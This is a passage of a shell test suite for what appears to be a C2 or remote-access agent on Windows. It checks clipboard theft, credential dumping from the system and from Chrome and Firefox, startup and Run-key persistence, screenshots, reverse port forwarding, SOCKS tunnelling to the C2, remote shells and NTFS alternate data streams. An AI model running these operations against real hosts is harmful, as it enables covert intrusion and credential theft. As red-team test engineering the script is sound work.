        check "file:read error path reports failure" 1 "no output within ${CMD_TIMEOUT}s"
    fi
}

# send_cmd_file <payload-json-file> - command POST with an on-disk body
# (1 MB uploads blow past comfortable argv sizes).
send_cmd_file() {
    RESP=$(api_post_file "/api/hosts/${SID}/command" "$1") || return 1
    REQ_ID=$(printf '%s' "$RESP" | grep -oE '"request_id": ?[0-9]+' | grep -oE '[0-9]+' | head -n 1)
    [ -n "$REQ_ID" ]
}

# --- ext: Rhai extensions with job-output polls ---------------------------

seg_ext() {
    if ext_run sysinfo "$EXT_TIMEOUT"; then
        case "$OUT" in
            *"CLIENT TELEMETRY"*) check "ext sysinfo validated output" 0 ;;
            ?*) check "ext sysinfo validated output" 1 "unexpected output: $(printf '%s' "$OUT" | head -c 120)" ;;
            *)  check "ext sysinfo validated output" 1 "empty output" ;;
        esac
    else
        check "ext sysinfo validated output" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi

    if ext_run ps "$EXT_TIMEOUT"; then
        case "$OUT" in
            ?*) check "ext ps returns non-empty output" 0 ;;
            *)  check "ext ps returns non-empty output" 1 "empty output" ;;
        esac
    else
        check "ext ps returns non-empty output" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi

    if ext_run env_audit "$EXT_TIMEOUT"; then
        case "$OUT" in
            ?*) check "ext env_audit returns non-empty output" 0 ;;
            *)  check "ext env_audit returns non-empty output" 1 "empty output" ;;
        esac
    else
        check "ext env_audit returns non-empty output" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi

    agent_alive && check "agent alive after ext segment" 0 \
        || check "agent alive after ext segment" 1 "session $SID gone"
}

# --- media: clipboard, screenshot, dep ledger ------------------------------

seg_media() {
    CLIP_MARK="WINFUNCS_CLIP_$$"
    if send_cmd "shell Set-Clipboard -Value \"$CLIP_MARK\"" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        check "Set-Clipboard executed" 0
    else
        check "Set-Clipboard executed" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if ext_run clipboard_thief "$EXT_TIMEOUT"; then
        case "$OUT" in
            *"$CLIP_MARK"*) check "clipboard_thief roundtrip" 0 ;;
            *) check "clipboard_thief roundtrip" 1 "output missing clip marker" ;;
        esac
    else
        check "clipboard_thief roundtrip" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi

    SHOT_SENT=0
    if ext_run screenshot "$EXT_TIMEOUT"; then
        case "$OUT" in
            *"SCREENSHOT_DUMP"*) SHOT_SENT=1; check "screenshot accepted by agent" 0 ;;
            *"unavailable"*|*"Error"*)
                check "screenshot accepted by agent" 1 "agent reported: $(printf '%s' "$OUT" | head -c 120)" ;;
            *) check "screenshot accepted by agent" 1 "unexpected output: $(printf '%s' "$OUT" | head -c 120)" ;;
        esac
    else
        check "screenshot accepted by agent" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi

    _elapsed=0; SHOT_FOUND=0
    while [ "$_elapsed" -lt "$SHOT_TIMEOUT" ]; do
        SHOTS=$(api_get "/api/hosts/${SID}/screenshots" 2>/dev/null) || SHOTS=""
        # Response: {"folders":[...],"shots":[...]} - a non-empty shots
        # array starts with a '{' entry right after the opening '['.
        case "$SHOTS" in
            *'"shots":[{'*) SHOT_FOUND=1; break ;;
            *'"shots": [{'*) SHOT_FOUND=1; break ;;
            *) : ;;
        esac
        sleep 5; _elapsed=$((_elapsed + 5))
    done
    if [ "$SHOT_FOUND" = "1" ]; then
        check "screenshot artifact in /api/hosts/:id/screenshots" 0
    else
        check "screenshot artifact in /api/hosts/:id/screenshots" 1 "no artifact within ${SHOT_TIMEOUT}s"
    fi

    DEPS=$(api_get "/api/sessions/${SID}/modules" 2>/dev/null) || DEPS=""
    case "$DEPS" in
        *'"dep_id":"mediapack","event":"fetch"'*|*'"dep_id": "mediapack", "event": "fetch"'*)
            check "mediapack fetched (dep ledger grant)" 0 ;;
        *) check "mediapack fetched (dep ledger grant)" 1 "no mediapack fetch event in ledger" ;;
    esac

    agent_alive && check "agent alive after media segment" 0 \
        || check "agent alive after media segment" 1 "session $SID gone"
}

# --- cred: credential extensions must not kill the agent ------------------

seg_cred() {
    if ext_run cred_sweep "$EXT_TIMEOUT"; then
        case "$OUT" in
            *"{"*|*"["*) check "cred_sweep returns structured output" 0 ;;
            *) check "cred_sweep returns structured output" 1 "no JSON markers in output" ;;
        esac
    else
        check "cred_sweep returns structured output" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi
    agent_alive && check "agent alive after cred_sweep" 0 \
        || check "agent alive after cred_sweep" 1 "session $SID gone"

    if ext_run cred_dump "$EXT_TIMEOUT"; then
        case "$OUT" in
            *"{"*|*"["*) check "cred_dump returns structured output" 0 ;;
            *) check "cred_dump returns structured output" 1 "no JSON markers in output" ;;
        esac
    else
        check "cred_dump returns structured output" 1 "no final job output within ${EXT_TIMEOUT}s"
    fi
    agent_alive && check "agent alive after cred_dump" 0 \
        || check "agent alive after cred_dump" 1 "session $SID gone"

    # Browser stores may be empty on the test box: assert the extension
    # produces its structured report and the agent survives - NOT content.
    for ext in cred_chrome cred_firefox; do
        if ext_run "$ext" "$EXT_TIMEOUT"; then
            case "$OUT" in
                *"{"*) check "$ext structured report (agent survives)" 0 ;;
                *) check "$ext structured report (agent survives)" 1 "no JSON document in output" ;;
            esac
        else
            check "$ext structured report (agent survives)" 1 "no final job output within ${EXT_TIMEOUT}s"
        fi
        agent_alive && check "agent alive after $ext" 0 \
            || check "agent alive after $ext" 1 "session $SID gone"
    done
}

# --- persist: install / list / remove cycles -------------------------------

seg_persist() {
    AGENT_PATH="${REMOTE_DIR}\\${AGENT_IMAGE}"

    if send_cmd "persist:startup winfuncs_svc.exe $AGENT_PATH" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "persist:startup install" 0 \
            || check "persist:startup install" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "persist:startup install" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "persist:list" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT" in
            *winfuncs_svc.exe*) check "persist:list shows startup entry" 0 ;;
            *) check "persist:list shows startup entry" 1 "entry missing" ;;
        esac
    else
        check "persist:list shows startup entry" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "persist:startup_remove winfuncs_svc.exe" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "persist:startup_remove" 0 \
            || check "persist:startup_remove" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "persist:startup_remove" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "persist:list" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT" in
            *winfuncs_svc.exe*) check "startup entry removed (cleanup)" 1 "entry still present" ;;
            *) check "startup entry removed (cleanup)" 0 ;;
        esac
    else
        check "startup entry removed (cleanup)" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if send_cmd "persist:run winfuncs_run $AGENT_PATH" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "persist:run install" 0 \
            || check "persist:run install" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "persist:run install" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "persist:list" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT" in
            *winfuncs_run*) check "persist:list shows run entry" 0 ;;
            *) check "persist:list shows run entry" 1 "entry missing" ;;
        esac
    else
        check "persist:list shows run entry" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "persist:run_remove winfuncs_run" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "persist:run_remove" 0 \
            || check "persist:run_remove" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "persist:run_remove" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "persist:list" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT" in
            *winfuncs_run*) check "run entry removed (cleanup)" 1 "entry still present" ;;
            *) check "run entry removed (cleanup)" 0 ;;
        esac
    else
        check "run entry removed (cleanup)" 1 "no output within ${CMD_TIMEOUT}s"
    fi
}

# --- net: reverse port forward + socks proxy -------------------------------

seg_net() {
    RPF_PORT=$((20000 + $$ % 15000))
    RPF_BODY="{\"bind_port\":$RPF_PORT,\"target_host\":\"${TEST_C2_HOST:-127.0.0.1}\",\"target_port\":$TEST_C2_PORT}"
    if api_post "/api/hosts/${SID}/rportfwd" "$RPF_BODY" >/dev/null; then
        check "rportfwd start" 0
    else
        check "rportfwd start" 1 "POST failed"
    fi
    sleep 2
    RPF_LIST=$(api_get "/api/rportfwds" 2>/dev/null) || RPF_LIST=""
    case "$RPF_LIST" in
        *"\"bind_port\":$RPF_PORT"*|*"\"bind_port\": $RPF_PORT"*)
            check "rportfwd listed" 0 ;;
        *"$RPF_PORT"*) check "rportfwd listed" 0 ;;
        *) check "rportfwd listed" 1 "port $RPF_PORT not in /api/rportfwds" ;;
    esac
    if api_delete "/api/hosts/${SID}/rportfwd" "{\"bind_port\":$RPF_PORT}" >/dev/null; then
        check "rportfwd stop" 0
    else
        check "rportfwd stop" 1 "DELETE failed"
    fi
    sleep 1
    RPF_LIST=$(api_get "/api/rportfwds" 2>/dev/null) || RPF_LIST=""
    case "$RPF_LIST" in
        *"$RPF_PORT"*) check "rportfwd gone after stop" 1 "still listed" ;;
        *) check "rportfwd gone after stop" 0 ;;
    esac

    PROXY_RESP=$(api_post "/api/hosts/${SID}/proxy" "{}") || PROXY_RESP=""
    SOCKS_PORT=$(printf '%s' "$PROXY_RESP" | json_field socks_port)
    case "$SOCKS_PORT" in
        ''|*[!0-9]*) check "socks start" 1 "no socks_port in response" ;;
        *) check "socks start" 0 ;;
    esac
    if [ -n "$SOCKS_PORT" ] && [ "$SOCKS_PORT" != "0" ]; then
        sleep 3
        # The agent-side TLS listener is not an HTTP server, so a raw
        # https curl may finish with "empty reply" (52) or a recv error
        # (56): both still prove the TCP tunnel carried the connection.
        # 0 is a clean response. Any other curl exit means the tunnel
        # itself failed.
        curl -s -k --max-time 25 \
            -x "socks5h://127.0.0.1:$SOCKS_PORT" \
            "https://${TEST_C2_HOST:-127.0.0.1}:${TEST_C2_PORT}/" \
            >/dev/null 2>&1
        CURL_RC=$?
        case " 0 52 56 " in
            *" $CURL_RC "*) check "https request through socks to C2" 0 ;;
            *) check "https request through socks to C2" 1 "curl exit $CURL_RC" ;;
        esac
    else
        check "https request through socks to C2" 1 "no socks port"
    fi
    if api_delete "/api/hosts/${SID}/proxy" >/dev/null; then
        check "socks stop" 0
    else
        check "socks stop" 1 "DELETE failed"
    fi
    sleep 1
    PROXIES=$(api_get "/api/proxies" 2>/dev/null) || PROXIES=""
    case "$PROXIES" in
        *"\"session_id\":$SID"*|*"\"session_id\": $SID"*)
            check "socks gone after stop" 1 "proxy still listed" ;;
        *) check "socks gone after stop" 0 ;;
    esac
}

# --- pty: open, attach, write marker, read, close --------------------------

# pty_text <ndjson-file> - concatenate the base64 "out" events into text.
pty_text() {
    python3 - "$1" <<'PYEOF'
import sys, json, base64
chunks = []
try:
    with open(sys.argv[1]) as fh:
        for line in fh:
            line = line.strip()
            if not line:
                continue
            try:
                ev = json.loads(line)
            except Exception:
                continue
            if ev.get("type") == "out":
                chunks.append(base64.b64decode(ev.get("data", "")))
    sys.stdout.buffer.write(b"".join(chunks))
except Exception:
    pass
PYEOF
}

seg_pty() {
    PTY_RESP=$(api_post "/api/sessions/${SID}/pty" \
        '{"shell":"cmd","cols":120,"rows":30}') || PTY_RESP=""
    PTY_ID=$(printf '%s' "$PTY_RESP" | json_field pty_id)
    if [ -n "$PTY_ID" ]; then
        check "pty open acknowledged" 0
    else
        check "pty open acknowledged" 1 "no pty_id (resp: $(printf '%s' "$PTY_RESP" | head -c 120))"
    fi

    PTY_NDJSON="$WORKDIR/pty.ndjson"
    PTY_MARK="WINFUNCS_PTY_$$"
    if [ -n "$PTY_ID" ]; then
        # Attach the live output stream FIRST, then write: events are
        # broadcast to subscribers, so a late attach misses early output.
        curl -s -N --max-time "$PTY_TIMEOUT" \
            -H "X-API-KEY: $API_KEY" \
            "${API_URL}/api/sessions/${SID}/pty?stream=1&id=${PTY_ID}" \
            >"$PTY_NDJSON" 2>/dev/null &
        PTY_CURL_PID=$!
        sleep 2

        WRITE_B64=$(printf 'echo %s\r\n' "$PTY_MARK" | base64 | tr -d '\n')
        api_post "/api/sessions/${SID}/pty/${PTY_ID}/write" \
            "{\"data_b64\":\"$WRITE_B64\"}" >/dev/null \
            && check "pty write marker" 0 \
            || check "pty write marker" 1 "write POST failed"

        _elapsed=0; PTY_FOUND=0
        while [ "$_elapsed" -lt "$PTY_TIMEOUT" ]; do
            sleep 3; _elapsed=$((_elapsed + 3))
            if [ -s "$PTY_NDJSON" ]; then
                case "$(pty_text "$PTY_NDJSON")" in
                    *"$PTY_MARK"*) PTY_FOUND=1; break ;;
                esac
            fi
        done
        [ "$PTY_FOUND" = "1" ] \
            && check "pty read marker within ${PTY_TIMEOUT}s" 0 \
            || check "pty read marker within ${PTY_TIMEOUT}s" 1 "marker not echoed"

        api_post "/api/sessions/${SID}/pty/${PTY_ID}/close" "{}" >/dev/null \
            && check "pty close" 0 \
            || check "pty close" 1 "close POST failed"
        kill "$PTY_CURL_PID" 2>/dev/null
        wait "$PTY_CURL_PID" 2>/dev/null
    else
        check "pty write marker" 1 "no pty id"
        check "pty read marker within ${PTY_TIMEOUT}s" 1 "no pty id"
        check "pty close" 1 "no pty id"
    fi
}

# --- ads: NTFS alternate data streams ---------------------------------------

seg_ads() {
    ADS_PATH="${REMOTE_DIR}\\ads_seed.txt"
    ADS_B64=$(printf '%s' "WINFUNCS_ADS_SEED" | base64 | tr -d '\n')
    if send_cmd "file:write|${REMOTE_DIR}|ads_seed.txt|${ADS_B64}" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "ads seed file written" 0 \
            || check "ads seed file written" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "ads seed file written" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    ADS_DATA=$(printf '%s' "WINFUNCS_ADS_DATA" | base64 | tr -d '\n')
    if send_cmd "ads:write ${ADS_PATH} winfuncs_stream ${ADS_DATA}" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "ads:write stream" 0 \
            || check "ads:write stream" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "ads:write stream" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if send_cmd "ads:list ${ADS_PATH}" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT" in
            *winfuncs_stream*) check "ads:list names the seeded stream" 0 ;;
            *) check "ads:list names the seeded stream" 1 "stream not listed: $(printf '%s' "$OUT" | head -c 120)" ;;
        esac
    else
        check "ads:list names the seeded stream" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if send_cmd "ads:list ${REMOTE_DIR}\\missing_ads_$$.txt" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        if [ -n "$OUT_ERR" ] || [ "$OUT_EXIT" != "0" ]; then
            check "ads:list missing-file error path" 0
        else
            check "ads:list missing-file error path" 1 "no error for missing file"
        fi
    else
        check "ads:list missing-file error path" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    agent_alive && check "agent alive after ads segment" 0 \
        || check "agent alive after ads segment" 1 "session $SID gone"
}

# --- soak: sustained mixed load ---------------------------------------------

seg_soak() {
    SOAK_END=$(( $(date +%s) + WINFUNCS_SOAK_SECS ))
    SOAK_EXT_B64=$(printf 'return "soak-ok";' | base64 | tr -d '\n')
    say "  [soak] running for ${WINFUNCS_SOAK_SECS}s, one light op every ${SOAK_STEP}s"
    _iter=0
    while [ "$(date +%s)" -lt "$SOAK_END" ]; do
        _iter=$((_iter + 1))
        OP_START=$(date +%s)
        case $((_iter % 3)) in
            1)
                SOAK_MARK="SOAK_SHELL_$$_${_iter}"
                if send_cmd "shell echo $SOAK_MARK" && poll_cmd "$REQ_ID" 45; then
                    case "$OUT" in
                        *"$SOAK_MARK"*) check "soak op $_iter (shell)" 0 ;;
                        *) check "soak op $_iter (shell)" 1 "marker missing" ;;
                    esac
                else
                    check "soak op $_iter (shell)" 1 "no output within 45s"
                fi ;;
            2)
                if send_cmd "fs:ls C:\\" && poll_cmd "$REQ_ID" 45; then
                    case "$OUT" in
                        *Users*) check "soak op $_iter (fs:ls)" 0 ;;
                        *) check "soak op $_iter (fs:ls)" 1 "unexpected output" ;;
                    esac
                else
                    check "soak op $_iter (fs:ls)" 1 "no output within 45s"
                fi ;;
            0)
                if send_cmd "ext:load $SOAK_EXT_B64" && poll_ext "$REQ_ID" 45; then
                    case "$OUT" in
                        *soak-ok*) check "soak op $_iter (ext light)" 0 ;;
                        *) check "soak op $_iter (ext light)" 1 "unexpected output" ;;
                    esac
                else
                    check "soak op $_iter (ext light)" 1 "no output within 45s"
                fi ;;
        esac
        OP_DONE=$(date +%s)
        _sleep=$((SOAK_STEP - (OP_DONE - OP_START)))
        [ "$_sleep" -gt 0 ] && sleep "$_sleep"
    done

    agent_alive && check "agent alive at end of soak" 0 \
        || check "agent alive at end of soak" 1 "session $SID gone"

    LAST_SEEN=$(host_field last_seen_secs 2>/dev/null) || LAST_SEEN=""
    case "$LAST_SEEN" in
        ''|*[!0-9]*) check "last_seen fresh at end of soak" 1 "no last_seen_secs" ;;
        *)
            [ "$LAST_SEEN" -le 60 ] \
                && check "last_seen fresh at end of soak" 0 \
                || check "last_seen fresh at end of soak" 1 "last_seen=${LAST_SEEN}s" ;;
    esac

    LAT_START=$(date +%s)
    LAT_MARK="SOAK_LATENCY_$$"
    if send_cmd "shell echo $LAT_MARK" && poll_cmd "$REQ_ID" 60; then
        case "$OUT" in
            *"$LAT_MARK"*) : ;;
            *) check "response latency sane at end of soak" 1 "marker missing" ;;
        esac
        LAT=$(( $(date +%s) - LAT_START ))
        [ "$LAT" -le 45 ] \
            && check "response latency sane at end of soak (${LAT}s)" 0 \
            || check "response latency sane at end of soak (${LAT}s)" 1 ">45s"
    else
        check "response latency sane at end of soak" 1 "no output within 60s"
    fi
}

# ========================================================================
# MAIN: run requested segments, report, exit
# ========================================================================

TOTAL_SEG=0
FAILED_SEG=0

# run_segment <name> <function>
run_segment() {
    case ",$WINFUNCS_SKIP," in
        *",$1,"*)
            say "SEGMENT $1: SKIP (0 checks)"
            printf '%s\t%s\t%s\t%s\n' "$1" "SKIP" 0 0 >> "$RESULTS_FILE"
            return ;;
    esac
    CHECKS=0; CHECKS_FAILED=0
    say "[winfuncs] --- segment: $1 ---"
    TOTAL_SEG=$((TOTAL_SEG + 1))
    "$2"
    if [ "$CHECKS_FAILED" -gt 0 ]; then
        FAILED_SEG=$((FAILED_SEG + 1))
        say "SEGMENT $1: FAIL ($CHECKS checks, $CHECKS_FAILED failed)"
        printf '%s\t%s\t%s\t%s\n' "$1" "FAIL" "$CHECKS" "$CHECKS_FAILED" >> "$RESULTS_FILE"
    else
        say "SEGMENT $1: PASS ($CHECKS checks)"
        printf '%s\t%s\t%s\t%s\n' "$1" "PASS" "$CHECKS" 0 >> "$RESULTS_FILE"
    fi
}

SELECTED=$(printf '%s' "$WINFUNCS_SEGMENTS" | tr ',' ' ')
for seg in $SELECTED; do
    case " $ALL_SEGMENTS " in
        *" $seg "*) run_segment "$seg" "seg_$seg" ;;
        *) say "[winfuncs] WARNING: unknown segment '$seg' - ignored" ;;
    esac
done

say "======================================================="
say "WINDOWS FUNCTIONAL SUMMARY"
say "  segments passed: $((TOTAL_SEG - FAILED_SEG)) / $TOTAL_SEG"

EXIT_CODE=0
[ "$FAILED_SEG" -gt 0 ] && EXIT_CODE=1

# JSON summary to stdout (machine-consumable for CI).
python3 - "$RESULTS_FILE" "$EXIT_CODE" <<'PYEOF'
import json, sys

results_file, exit_code = sys.argv[1], int(sys.argv[2])
segments = []
passed = failed = skipped = 0
try:
    with open(results_file) as fh:
        for line in fh:
            name, status, checks, failed_checks = line.rstrip("\n").split("\t")
            entry = {"name": name, "status": status,
                     "checks": int(checks), "failed_checks": int(failed_checks)}
            segments.append(entry)
            if status == "PASS":
                passed += 1
            elif status == "FAIL":
                failed += 1
            else:
                skipped += 1
except Exception:
    pass
print(json.dumps({
    "suite": "windows_functional",
    "segments": segments,
    "totals": {"passed": passed, "failed": failed, "skipped": skipped},
    "exit_code": exit_code,
}))
PYEOF

if [ "$EXIT_CODE" -eq 0 ]; then
    say "WINDOWS FUNCTIONAL PASS"
else
    say "WINDOWS FUNCTIONAL FAIL"
fi
exit "$EXIT_CODE"
